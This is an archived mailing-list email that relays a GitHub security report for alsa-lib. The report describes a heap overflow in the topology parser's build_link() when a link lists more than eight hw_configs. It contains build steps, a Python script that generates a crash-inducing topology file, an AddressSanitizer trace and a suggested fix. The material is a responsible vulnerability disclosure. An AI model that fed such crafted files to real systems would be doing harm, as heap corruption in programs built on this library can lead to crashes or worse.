Received: from alsa0.perex.cz (alsa0.perex.cz [77.48.224.243])
	(using TLSv1.3 with cipher TLS_AES_256_GCM_SHA384 (256/256 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id C2B0E606A31F
	for <alsa-devel@archiver.kernel.org>; Sat,  2 Jan 2027 07:22:41 +0000 (UTC)
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (1024-bit key) header.d=alsa-project.org header.i=@alsa-project.org header.a=rsa-sha256 header.s=default header.b=qw6uRyaY
Received: from alsa1.perex.cz (alsa1.perex.cz [45.14.194.44])
	(using TLSv1.3 with cipher TLS_AES_256_GCM_SHA384 (256/256 bits)
	 key-exchange X25519 server-signature RSA-PSS (4096 bits) server-digest SHA256)
	(No client certificate requested)
	by alsa0.perex.cz (Postfix) with ESMTPS id B937C60212;
	Sat,  2 Jan 2027 08:22:34 +0100 (CET)
DKIM-Filter: OpenDKIM Filter v2.11.0 alsa0.perex.cz B937C60212
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/simple; d=alsa-project.org;
	s=default; t=1798874559;
	bh=+AlifB44wK/9RsC3qJjyhomNzOK2bGk4rwzib3rEdvo=;
	h=From:To:In-Reply-To:References:Subject:Date:List-Id:List-Archive:
	 List-Help:List-Owner:List-Post:List-Subscribe:List-Unsubscribe:
	 From;
	b=qw6uRyaYP2MzZvPTn2mHwoRAHOUL/2WzIVSyjFzFn/coIt5a612p3Y8sO5ZlonK1g
	 7/bDzSQUmOJHUKeGMJWeiTKvNCRRpZAr/2nUXkDcoJiN5MufK4xXUqWiAxyVrm0kh8
	 2cOYmo/OkQUCeEaxGf8mF/slk5iqRIsVKw4GnVAU=
Received: by alsa1.perex.cz (Postfix, from userid 50401)
	id D2CDFF80602; Sat,  2 Jan 2027 08:22:09 +0100 (CET)
Received: from mailman-core.alsa-project.org (mailman-core.alsa-project.org [10.254.200.10])
	by alsa1.perex.cz (Postfix) with ESMTP id B2AEEF805FC;
	Sat,  2 Jan 2027 08:22:09 +0100 (CET)
Received: by alsa1.perex.cz (Postfix, from userid 50401)
	id 0B93BF8026D; Sat,  2 Jan 2027 08:22:04 +0100 (CET)
X-Spam-Checker-Version: SpamAssassin 4.0.1 (2024-03-26) on
	aws-us-west-2-korg-listserv-alma10-1
X-Spam-Level: 
X-Spam-Status: No, score=-11.1 required=3.0 tests=BAYES_00,DKIM_SIGNED,
	DKIM_VALID,DKIM_VALID_AU,DKIM_VALID_EF,MAILING_LIST_MULTI,
	MENTIONS_GIT_HOSTING,SPF_HELO_PASS,SPF_PASS autolearn=ham
	autolearn_force=no version=4.0.1
Authentication-Results: alsa1.perex.cz; arc=none smtp.remote-ip=45.14.194.44
ARC-Seal: i=1; d=alsa-project.org; s=arc; a=rsa-sha256; cv=none; t=1798874523;
	b=Ttz/Mvb2lHuKp549ySeTnH82Ma/z3XYenZkPKNhzx1OE7qe5RpSgyxLazBDaIAMH57H1
	 Feu2zNNJ6l9uOiVYmHXTwp/7nzCbWrdWrphkElW1xwsAh0ftEv5uF0PdQmrW8x/NnVXtq
	 JCecgfuDR/IOCU/6CUrWPNwKRWd4yvg/j7eAXa0+Ir6bstYiW30ZIQWWZKhxgmsoh95/F
	 XHQGw7yY1QZ2Z/HRVq04Me7c1XTUHaYGQzH+kJCgaFKw9rB/NcLSCSddmjOBl26GS2WqI
	 vs0aqBy1HoUFSXIPiYHSpCD6jAoQqlJHwA3bGS3tCwkq7O5nnaURcUIkqIE6kKRbRoA==
ARC-Message-Signature: i=1; d=alsa-project.org; s=arc; a=rsa-sha256;
	c=relaxed/simple; t=1798874523;
	h=MIME-Version:From:To:Message-Id:Subject;
	bh=+AlifB44wK/9RsC3qJjyhomNzOK2bGk4rwzib3rEdvo=;
	b=emxXgFKxSxoOl2nOKW4l1G/u2IQz4AVgjBpilpG/3Na9cXYez7g506VzkZCujN1yCkuV
	 VR/ZiB3DzohnZRpULUAzr0Z69OGsUPdt/MAp9rItOOq/PcoTIKjdsXscUraic6laziaQr
	 +jdzpOdUFQswITMOIKvC4pIin5wcVuoqthzxe86VLZRUSC0I4OrLtn7e0NumqdtWxs14m
	 VMK+qwJbBzvQW8g1y6/tF1yeyxrHTJYzdZT0+m+8v66AnsPVFhKSNY7gOjTGCUwoHQQvG
	 euxqEm/l8QzXVdckbMw5KPe9e0nZTVp4X2gUYFC1x8IfO4ux9tyJi34BSsjzyUS3mOw==
ARC-Authentication-Results: i=1; alsa1.perex.cz;
	arc=none smtp.remote-ip=45.14.194.44
Received: from webhooks-bot.alsa-project.org (vmi2259423.contaboserver.net
 [45.14.194.44])
	by alsa1.perex.cz (Postfix) with ESMTP id 74CD7F80072
	for <alsa-devel@alsa-project.org>; Sat,  2 Jan 2027 08:22:02 +0100 (CET)
DKIM-Filter: OpenDKIM Filter v2.11.0 alsa1.perex.cz 74CD7F80072
X-Archived-By: <archiver.kernel.org>
MIME-Version: 1.0
Content-Type: text/plain; charset="us-ascii"
Content-Transfer-Encoding: 7bit
From: GitHub issues - edited <github@alsa-project.org>
To: alsa-devel@alsa-project.org
Message-Id: <18f6e2d8c789e500-webhooks-bot@alsa-project.org>
In-Reply-To: <18f6e2d8c7827200-webhooks-bot@alsa-project.org>
References: <18f6e2d8c7827200-webhooks-bot@alsa-project.org>
Subject: [Security] topology: heap overflow write when a link has more than 8
 hw_configs
Date: Sat,  2 Jan 2027 08:22:04 +0100 (CET)
Message-ID-Hash: TYVDEZ6Z5GAXDVM5HAJ76AB2IKRARFAB
X-Message-ID-Hash: TYVDEZ6Z5GAXDVM5HAJ76AB2IKRARFAB
X-MailFrom: github@alsa-project.org
X-Mailman-Rule-Misses: dmarc-mitigation; no-senders; approved; loop;
 banned-address; header-match-alsa-devel.alsa-project.org-0;
 header-match-alsa-devel.alsa-project.org-1; emergency; member-moderation;
 nonmember-moderation; administrivia; implicit-dest; max-recipients; max-size;
 news-moderation; no-subject; digests; suspicious-header
X-Mailman-Version: 3.3.10
Precedence: list
List-Id: "Alsa-devel mailing list for ALSA developers -
 http://www.alsa-project.org" <alsa-devel.alsa-project.org>
Archived-At: 
 <https://mailman.alsa-project.org/hyperkitty/list/alsa-devel@alsa-project.org/message/TYVDEZ6Z5GAXDVM5HAJ76AB2IKRARFAB/>
List-Archive: 
 <https://mailman.alsa-project.org/hyperkitty/list/alsa-devel@alsa-project.org/>
List-Help: <mailto:alsa-devel-request@alsa-project.org?subject=help>
List-Owner: <mailto:alsa-devel-owner@alsa-project.org>
List-Post: <mailto:alsa-devel@alsa-project.org>
List-Subscribe: <mailto:alsa-devel-join@alsa-project.org>

alsa-project/alsa-lib issue #558 was edited from OwenSanzas:

# topology: heap overflow write with more than 8 hw_configs in a link

## Summary

A release build of `alsatplg` ends with SIGSEGV on the input below. Heap write of 120 bytes per additional entry, with content from the file.

Tested with alsa-lib git 8b5f6c1a6c36 and alsa-utils git b61ec9e8a25b, x86_64, clang.

## Root cause

`src/topology/pcm.c:268 build_link()`

`build_link()` copies each referenced `SectionHWConfig` to `link->hw_config[num_hw_configs]`. The array has `SND_SOC_TPLG_HW_CONFIG_MAX` (8) entries, and the index is never checked.

## Steps to reproduce

```sh
git clone https://github.com/alsa-project/alsa-lib
git clone https://github.com/alsa-project/alsa-utils
cd alsa-lib && autoreconf -fi && ./configure --enable-static --disable-shared CC=clang \
  CFLAGS="-g -O1 -fsanitize=address -fno-omit-frame-pointer" LDFLAGS=-fsanitize=address && make -j8; cd ..
printf '#define SND_UTIL_VERSION_STR "git"\n#define ALSA_TOPOLOGY_PLUGIN_DIR "."\n' > aconfig.h
clang -g -fsanitize=address -I. -Ialsa-utils/include -Ialsa-lib/include alsa-utils/topology/*.c alsa-lib/src/topology/.libs/libatopology.a \
  -Wl,--whole-archive alsa-lib/src/.libs/libasound.a -Wl,--no-whole-archive -lm -ldl -lpthread -lrt -o alsatplg
python3 - > poc.conf <<'EOF'
for i in range(40):
    print('SectionHWConfig."h%d" { id "%d" format "I2S" bclk "codec_consumer" fsync "codec_consumer" }' % (i, i))
print('SectionBE."be" { index "0" id "0" stream_name "s" hw_configs [ %s ] }' % ' '.join('"h%d"' % i for i in range(40)))
EOF
./alsatplg -c poc.conf -o out.tplg
```

```
AddressSanitizer: heap-buffer-overflow
WRITE of size 120
    __asan_memcpy  (interceptor)
    build_link  src/topology/pcm.c:268
    tplg_build_links  src/topology/pcm.c:314
    tplg_build_integ  src/topology/parser.c:199
    tplg_build  src/topology/parser.c:234
    snd_tplg_build_bin  src/topology/parser.c:337
    compile  alsa-utils/topology/topology.c:347
    main  alsa-utils/topology/topology.c:540
    _start  (interceptor)
```

Without AddressSanitizer: an unmodified release build of `alsatplg` ends with SIGSEGV, 3 of 3 runs.

## Impact

- Type: heap-buffer-overflow (CWE-787)
- `alsatplg` and every program that builds a crafted topology file with `snd_tplg_build_file()`, `snd_tplg_build()` or `snd_tplg_build_bin()` corrupt the heap.

## Suggested fix

Check `num_hw_configs` against `SND_SOC_TPLG_HW_CONFIG_MAX` before the copy.

Could you please let me know whether a CVE has been or will be requested?

Reported by Ze Sheng (Team FuzzingBrain / Aisle Research).

Issue URL     : https://github.com/alsa-project/alsa-lib/issues/558
Repository URL: https://github.com/alsa-project/alsa-lib
